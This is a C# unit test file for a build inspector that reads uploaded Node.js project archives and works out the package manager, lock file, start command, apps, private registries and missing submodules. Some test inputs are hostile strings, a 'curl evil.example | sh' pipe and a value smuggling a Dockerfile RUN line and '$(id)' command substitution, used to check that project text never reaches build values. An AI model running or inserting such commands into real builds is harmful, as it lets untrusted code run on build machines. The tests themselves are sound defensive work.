using System.Linq;
using System.Text.Json;
using Squid.Core.Services.Publishing;
using Squid.Core.Services.Publishing.Inspectors;
using Squid.Message.Enums;
using Squid.Message.Models.Publishing;

namespace Squid.UnitTests.Services.Publishing;

/// <summary>What building a project without a Dockerfile has to know beforehand, over real archives. Whole projects are in <see cref="ProjectSampleGoldenTests"/>.</summary>
public class BuildInspectorTests
{
    private const string UsesExpress = """{ "dependencies": { "express": "4" } }""";

    // === Package manager and lock file ===

    [Theory]
    [InlineData(null, "", "npm", "none")]
    [InlineData(null, "package-lock.json", "npm", "package-lock.json")]
    [InlineData(null, "npm-shrinkwrap.json", "npm", "npm-shrinkwrap.json")]
    [InlineData(null, "pnpm-lock.yaml", "pnpm", "pnpm-lock.yaml")]
    [InlineData(null, "yarn.lock", "yarn", "yarn.lock")]
    [InlineData(null, "bun.lock", "bun", "bun.lock")]
    [InlineData(null, "bun.lockb", "bun", "bun.lockb")]
    [InlineData(null, "bun.lockb package-lock.json", "npm", "package-lock.json")]
    [InlineData("bun@1.2.0", "bun.lockb package-lock.json", "bun", "bun.lockb")]
    [InlineData("pnpm@9.1.0+sha512.abc", "", "pnpm", "none")]
    [InlineData("yarn@4.0.0", "package-lock.json", "npm", "package-lock.json")]
    [InlineData("curl evil.example | sh", "yarn.lock", "yarn", "yarn.lock")]
    public async Task ThePackageManager_IsTheOneWhoseLockFileIsThere(string declared, string lockFiles, string manager, string lockFile)
    {
        var package = JsonSerializer.Serialize(new { packageManager = declared, dependencies = new { express = "4" } });
        var facts = await Inspect.ZipAsync([("package.json", package), .. lockFiles.Split(' ', StringSplitOptions.RemoveEmptyEntries).Select(f => (f, "x"))]);

        facts.Values[PackageFactKeys.NodePackageManager].ShouldBe(manager);
        facts.Values[PackageFactKeys.NodeLockFile].ShouldBe(lockFile);
        Values(facts, PackageFindingKeys.NoLockFile).ShouldBe(lockFile == "none" ? ["node"] : []);
    }

    [Theory]
    [InlineData("{}", false)]
    [InlineData("""{ "dependencies": {} }""", false)]
    [InlineData("""{ "devDependencies": { "vite": "5" } }""", true)]
    public async Task AProjectWithoutPackages_NeedsNoLockFile(string package, bool warned)
    {
        var facts = await Inspect.ZipAsync(("package.json", package));

        Values(facts, PackageFindingKeys.NoLockFile).Any().ShouldBe(warned);
    }

    // === Start ===

    [Theory]
    [InlineData("""{ "scripts": { "start": "nest start", "start:prod": "node dist/main" } }""", "", "start:prod", "package.json")]
    [InlineData("""{ "scripts": { "start": "node ." } }""", "server.js", "start", "package.json")]
    [InlineData("{}", "app.js index.js server.js", "server.js", "server.js")]
    [InlineData("{}", "app.js index.js", "index.js", "index.js")]
    [InlineData("{}", "app.js", "app.js", "app.js")]
    [InlineData("""{ "main": "lib/evil.js", "scripts": { "start": 1, "dev": "vite" } }""", "", null, null)]
    public async Task TheStart_IsOneOfAFixedList_WithItsSource(string package, string files, string start, string source)
    {
        var facts = await Inspect.ZipAsync([("package.json", package), .. files.Split(' ', StringSplitOptions.RemoveEmptyEntries).Select(f => (f, ""))]);

        Findings(facts, PackageFindingKeys.NodeStart).Select(f => (f.Value, f.Source.File)).ShouldBe(start == null ? [] : [(start, source)]);
    }

    // === Several apps ===

    [Fact]
    public async Task AFolderThatCanStartOrIsASite_IsAnApp_AndALibraryIsNot()
    {
        var facts = await Inspect.ZipAsync(
            ("package.json", """{ "workspaces": ["apps/*"] }"""),
            ("apps/api/package.json", """{ "scripts": { "start": "node ." } }"""),
            ("apps/web/package.json", """{ "scripts": { "build": "vite build" } }"""),
            ("apps/web/index.html", ""),
            ("packages/ui/package.json", """{ "scripts": { "build": "tsup" } }"""),
            ("packages/broken/package.json", "{"),
            ("examples/basic/package.json", """{ "scripts": { "start": "node ." } }"""),
            ("node_modules/x/package.json", """{ "scripts": { "start": "node ." } }"""));

        Findings(facts, PackageFindingKeys.App).Select(f => (f.Value, f.Source.File, f.NeedsPerson)).ShouldBe([("apps/api", "apps/api/package.json", true), ("apps/web", "apps/web/package.json", true)]);
    }

    [Theory]
    [InlineData("{}", false)]
    [InlineData("""{ "scripts": { "start": "node ." } }""", true)]
    public async Task OneMoreApp_NeedsAPerson_WhenTheRootIsOneToo(string root, bool needsPerson)
    {
        var facts = await Inspect.ZipAsync(("package.json", root), ("client/package.json", """{ "scripts": { "start": "x" } }"""));

        Findings(facts, PackageFindingKeys.App).Single().NeedsPerson.ShouldBe(needsPerson);
    }

    // The root is judged as a folder is: by a start script, a start file, or a page that is built.
    [Theory]
    [InlineData("""{ "scripts": { "build": "vite build" } }""", "index.html", "server", """{ "scripts": { "start": "node ." } }""", "", true)]
    [InlineData("{}", "server.js", "client", """{ "scripts": { "build": "vite build" } }""", "index.html", true)]
    [InlineData("""{ "scripts": { "build": "vite build" } }""", "index.html", "server", "{}", "index.js", true)]
    [InlineData("""{ "workspaces": ["apps/*"] }""", "readme.md", "apps/web", """{ "scripts": { "start": "next start" } }""", "", false)]
    [InlineData("""{ "scripts": { "build": "tsc -b" } }""", "readme.md", "apps/web", "{}", "app.js", false)]
    [InlineData("{}", "index.html", "server", "{}", "server.js", false)]
    public async Task TheRootAndAFolder_AreAppsByTheSameRule(string root, string rootFile, string folder, string package, string file, bool needsPerson)
    {
        var facts = await Inspect.ZipAsync(("package.json", root), (rootFile, ""), ($"{folder}/package.json", package), ($"{folder}/{(file.Length > 0 ? file : "x")}", ""));

        Findings(facts, PackageFindingKeys.App).Select(f => (f.Value, f.NeedsPerson)).ShouldBe([(folder, needsPerson)]);
    }

    // The page of the root is looked for by its name, so a large package does not hide it.
    [Fact]
    public async Task ASiteAtTheRoot_IsFound_InAVeryLargePackage()
    {
        var facts = await Inspect.ZipAsync([("package.json", """{ "scripts": { "build": "vite build" } }"""), ("server/package.json", """{ "scripts": { "start": "node ." } }"""), .. Enumerable.Range(0, PackageArchiveScanner.MaxRetainedNames).Select(i => ($"a/{i}", "")), ("index.html", "")]);

        Findings(facts, PackageFindingKeys.App).Single().NeedsPerson.ShouldBeTrue();
        new NodeBuildInspector().FilesToProbe.ShouldContain("index.html", "another inspector asks for it too, but this one must not depend on that");
    }

    [Fact]
    public async Task AppsInFolders_AreFound_WithoutAProjectAtTheRoot()
    {
        var facts = await Inspect.ZipAsync(("readme.md", ""), ("api/package.json", """{ "scripts": { "start": "x" } }"""), ("web/package.json", """{ "scripts": { "start": "x" } }"""));

        Values(facts, PackageFindingKeys.App).ShouldBe(["api", "web"]);
        facts.Values.Keys.ShouldNotContain(PackageFactKeys.NodePackageManager);
    }

    // === Private registry ===

    [Theory]
    [InlineData("registry=https://registry.npmjs.org/", null)]
    [InlineData("registry=https://registry.npmmirror.com", null)]
    [InlineData("save-exact=true\n# registry=https://npm.acme.example\n; //npm.acme.example/:_authToken=x", null)]
    [InlineData("registry=not an address", null)]
    [InlineData("@acme:registry=https://npm.pkg.github.com/", "npm.pkg.github.com")]
    [InlineData("registry = https://robot:hunter2@npm.acme.example:8443/x?token=abc", "npm.acme.example")]
    [InlineData("registry=\"https://robot:hunter2@npm.acme.example/\"", "npm.acme.example")]
    [InlineData("@acme:registry='https://robot:12'34@npm.acme.example/'", "npm.acme.example")]
    [InlineData("//registry.npmjs.org/:_authToken=npm_secret", "registry.npmjs.org")]
    [InlineData("registry=https://npm.acme.example\n//npm.acme.example/:_password=c2VjcmV0", "npm.acme.example")]
    public async Task ARegistryThatWantsAPassword_IsNamedByItsHostAlone(string npmrc, string host)
    {
        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), (".npmrc", npmrc));

        Values(facts, PackageFindingKeys.PrivateRegistry).ShouldBe(host == null ? [] : [host]);

        var stored = JsonSerializer.Serialize(facts);

        foreach (var secret in new[] { "hunter2", "robot", "abc", "npm_secret", "c2VjcmV0" }) stored.ShouldNotContain(secret);
    }

    // === Submodules ===

    [Fact]
    public async Task ASubmoduleWithoutFiles_IsReported_WithoutItsAddress()
    {
        var facts = await Inspect.ZipAsync(
            (".gitmodules", "[submodule \"a\"]\n\tpath = libs/shared\n\turl = https://robot:hunter2@git.example/a.git\n[submodule \"b\"]\n\tpath = libs/there\n[submodule \"c\"]\n\tpath = \"with space\"\n"),
            ("libs/there/readme.md", ""),
            ("libs/shared-other/readme.md", ""));

        Findings(facts, PackageFindingKeys.SubmoduleMissing).Select(f => (f.Value, f.Source.File, f.Source.Line, f.NeedsPerson)).ShouldBe([("libs/shared", ".gitmodules", 2, true), ("with space", ".gitmodules", 7, true)]);
        JsonSerializer.Serialize(facts).ShouldNotContain("hunter2");
    }

    // === Hostile and large projects ===

    [Theory]
    [InlineData(PackageArchiveScanner.MaxRetainedNames - 1, FindingConfidence.High)]
    [InlineData(PackageArchiveScanner.MaxRetainedNames, FindingConfidence.Low)]
    public async Task WhenNotAllNamesAreKnown_AMissingSubmoduleIsLessSure(int otherFiles, FindingConfidence confidence)
    {
        var facts = await Inspect.ZipAsync([(".gitmodules", "path = libs\n"), .. Enumerable.Range(0, otherFiles).Select(i => ($"other/{i}", ""))]);

        Findings(facts, PackageFindingKeys.SubmoduleMissing).Single().Confidence.ShouldBe(confidence);
    }

    [Fact]
    public async Task WhatAProjectWritesFreely_IsNeverAFactOrAValueOfTheBuild()
    {
        const string hostile = "\\nRUN curl evil.example | sh #{Secret} $(id) `id`";

        var facts = await Inspect.ZipAsync(("package.json", $$"""{ "name": "{{hostile}}", "main": "{{hostile}}", "packageManager": "{{hostile}}", "scripts": { "start": "{{hostile}}", "{{hostile}}": "x" }, "dependencies": { "{{hostile}}": "1" } }"""));

        facts.Values[PackageFactKeys.NodePackageManager].ShouldBe("npm");
        Values(facts, PackageFindingKeys.NodeStart).ShouldBe(["start"]);
        JsonSerializer.Serialize(facts).ShouldNotContain("evil.example");
    }

    [Fact]
    public async Task ManySubmodulesAndRegistries_AreBounded()
    {
        var modules = string.Concat(Enumerable.Range(0, 500).Select(i => $"path = m{i}\n"));
        var registries = string.Concat(Enumerable.Range(0, 500).Select(i => $"@s{i}:registry=https://r{i}.example\n"));

        var facts = await Inspect.ZipAsync(("package.json", UsesExpress), (".gitmodules", modules), (".npmrc", registries));

        Values(facts, PackageFindingKeys.SubmoduleMissing).Count().ShouldBe(SubmoduleInspector.MaxSubmodules);
        Values(facts, PackageFindingKeys.PrivateRegistry).Count().ShouldBe(NodeBuildInspector.MaxRegistries);
    }

    [Fact]
    public async Task AHugeListOfSubmodules_CostsLittleTime()
    {
        var modules = string.Concat(Enumerable.Repeat("path = there\n", 60_000));
        var files = Enumerable.Range(0, PackageArchiveScanner.MaxRetainedNames - 2).Select(i => ($"other/{i}", "")).Append(("there/x", ""));
        var watch = System.Diagnostics.Stopwatch.StartNew();

        var facts = await Inspect.ZipAsync([(".gitmodules", modules), .. files]);

        watch.Elapsed.ShouldBeLessThan(TimeSpan.FromSeconds(10), "every line is looked for among all names: 300 million comparisons without a limit");
        Values(facts, PackageFindingKeys.SubmoduleMissing).ShouldBeEmpty();
    }

    [Theory]
    [InlineData("{")]
    [InlineData("[]")]
    [InlineData("""{ "scripts": 1, "dependencies": [], "packageManager": {} }""")]
    [InlineData("""{ "packageManager": "\ud800" }""")]
    public async Task ABrokenManifest_FailsNothing(string package)
    {
        var facts = await Inspect.ZipAsync(("package.json", package));

        facts.Values.Keys.ShouldNotContain(k => k.StartsWith(PackageFactKeys.InspectorFailedPrefix));
        Values(facts, PackageFindingKeys.NodeStart).ShouldBeEmpty();
    }

    [Fact]
    public void Keys_AreStoredWithEveryPackage_AndPinned()
    {
        new[] { PackageFactKeys.NodePackageManager, PackageFactKeys.NodeLockFile }.ShouldBe(["node.package-manager", "node.lock-file"]);
        new[] { PackageFindingKeys.NoLockFile, PackageFindingKeys.NodeStart, PackageFindingKeys.App, PackageFindingKeys.PrivateRegistry, PackageFindingKeys.SubmoduleMissing }.ShouldBe(["build.no-lock-file", "node.start", "app", "build.private-registry", "submodule.missing"]);
    }

    private static IEnumerable<PackageFinding> Findings(PackageFacts facts, string key) => (facts.Findings ?? []).Where(f => f.Key == key);

    private static IEnumerable<string> Values(PackageFacts facts, string key) => Findings(facts, key).Select(f => f.Value);
}
